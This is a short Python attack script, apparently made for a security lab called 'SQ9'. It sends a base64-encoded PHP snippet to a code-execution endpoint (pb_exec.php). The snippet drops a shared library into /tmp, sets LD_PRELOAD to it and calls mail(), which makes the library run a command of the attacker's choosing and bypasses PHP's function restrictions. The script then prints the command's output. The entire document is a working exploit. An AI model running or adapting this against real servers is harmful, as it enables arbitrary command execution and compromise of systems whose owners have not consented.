"""Execute a chosen command in the authorized SQ9 lab through PHP mail()."""

import base64
import pathlib
import sys

import requests


host, library_path, command_path = sys.argv[1:4]
library = pathlib.Path(library_path).read_bytes()
command = pathlib.Path(command_path).read_text().strip()
encoded_library = base64.b64encode(library).decode()
encoded_command = base64.b64encode(("( " + command + " ) > /tmp/sq9_cmd_out 2>&1").encode()).decode()
snippet = (
    f"file_put_contents('/tmp/sq9_exec.so',base64_decode('{encoded_library}'));"
    f"putenv('SQ9_LAB_COMMAND=' . base64_decode('{encoded_command}'));"
    "putenv('LD_PRELOAD=/tmp/sq9_exec.so');"
    "mail('test@example.invalid','SQ9 test','test');"
    "echo file_get_contents('/tmp/sq9_cmd_out');"
)
response = requests.post(
    f"http://{host}/pb_exec.php",
    data={"c": base64.b64encode(snippet.encode()).decode()},
    timeout=18,
)
print("HTTP", response.status_code)
print(response.text[-20000:])
